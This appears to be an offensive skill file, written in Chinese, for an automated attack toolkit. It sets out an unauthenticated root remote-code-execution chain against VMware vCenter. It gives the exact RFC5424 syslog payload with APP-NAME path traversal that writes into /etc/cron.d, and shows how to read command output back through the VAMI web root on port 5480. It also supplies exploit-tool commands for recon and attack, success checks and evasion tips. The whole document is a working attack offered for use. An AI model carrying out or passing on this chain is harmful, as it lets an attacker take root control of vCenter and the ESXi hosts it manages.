---
name: vcenter-vcstrike-2026
aliases: ["vc控制台能打穿吗", "syslog穿越写cron拿权限", "vcenter管理面版本对洞", "管理后台能写到机器上吗"]
description: "Use when 目标跑 vCenter（syslog 穿越写 cron）。"
version: 1.0.0
tags: [vcenter, vmware, vc-strike, cve-2026-59310, cve-2026-59309, 59310, 59309, unauth, root, rce, syslog, rsyslog, rfc5424, app-name, path-traversal, cron-d, vami, 5480, 514, 1514, srp, auth-bypass, appliance]
---

# VMware vCenter 未授权 root RCE（VC-Strike）

```
CVE-2026-59310  未授权 root RCE（rsyslog 模板注入）
CVE-2026-59309  SRP 认证绕过
前置：UDP 514/1514 可达（vCenter 默认收 syslog）
```

## 根因（最漂亮的一条）

vCenter 出厂 `rsyslog.conf` 自带这个模板：

```
$template rsyslogadminLoc, "/var/log/vmware/%app-name%/%app-name%-syslog.log"
```

**`%app-name%` 来自 RFC5424 报文的 APP-NAME 字段，完全攻击者可控且未过滤。**
往里塞 `../` 就能决定写哪个路径，塞换行就能控制行内容：

```
<134>1 <时间戳> h rsyslog/../../../../../etc/cron.d/pwn 1 ID47 - <payload>
```

结果：**以 root 身份往 `/etc/cron.d/` 写文件** → cron 一分钟后执行。

## 完整链（不需要反弹端口）

```
1. UDP 发 syslog → 写 /etc/cron.d/<名>（root 属主）
2. cron 执行 → 命令输出重定向到 VAMI 静态目录
   → /opt/vmware/share/htdocs/... （5480 端口 HTTP 可读）
3. 等 ~60s → curl 5480 读回结果
```

**这一步是精髓：出网被封也能拿结果。**

## 执行

```bash
cd TGSEC-Qtzuu/domains/0day-exploits/gh-2026-batch/chu0119__vc-strike
python3 -m vcstrike.cli --help

# 侦察：443/5480/514/1514/389/636/2020 + API 版本 + SASL 机制
python3 -m vcstrike.cli --target TARGET --recon

# 打
python3 -m vcstrike.cli --target TARGET --exploit
# 或 GUI
python3 -m vcstrike.gui
```

## 判据

```
L1  UDP 514 有响应 / 5480 开放         → 面在
L2  /etc/cron.d/ 下有新文件           → 写入成立（通过后续读回间接确认）
L3  5480 读到命令输出                 → root RCE 确认
```

## 指纹

```
5480  → vSphere VAMI 登录页
443   → vSphere Client
514/1514 → syslog 接收
```

## 坑

- **要 UDP 出网**。很多环境只放 TCP，先测 `nc -u`。
- vCenter 7/8 的 rsyslog 模板可能被改过，先读 `/etc/rsyslog.conf` 有没有 `%app-name%` 在模板里。
- 写入 cron.d 的文件名不能带点（cron 忽略带点的），用 `pwn` 这种。
- 打完整台 vCenter 会连带 ESXi 管理面，**动手前确认这是要打的那台**。

## 关联

`cloud-cred-to-host-rce`、`infra-app-rce-pack-2026`、`windows-kernel-rce-pack-2026`。
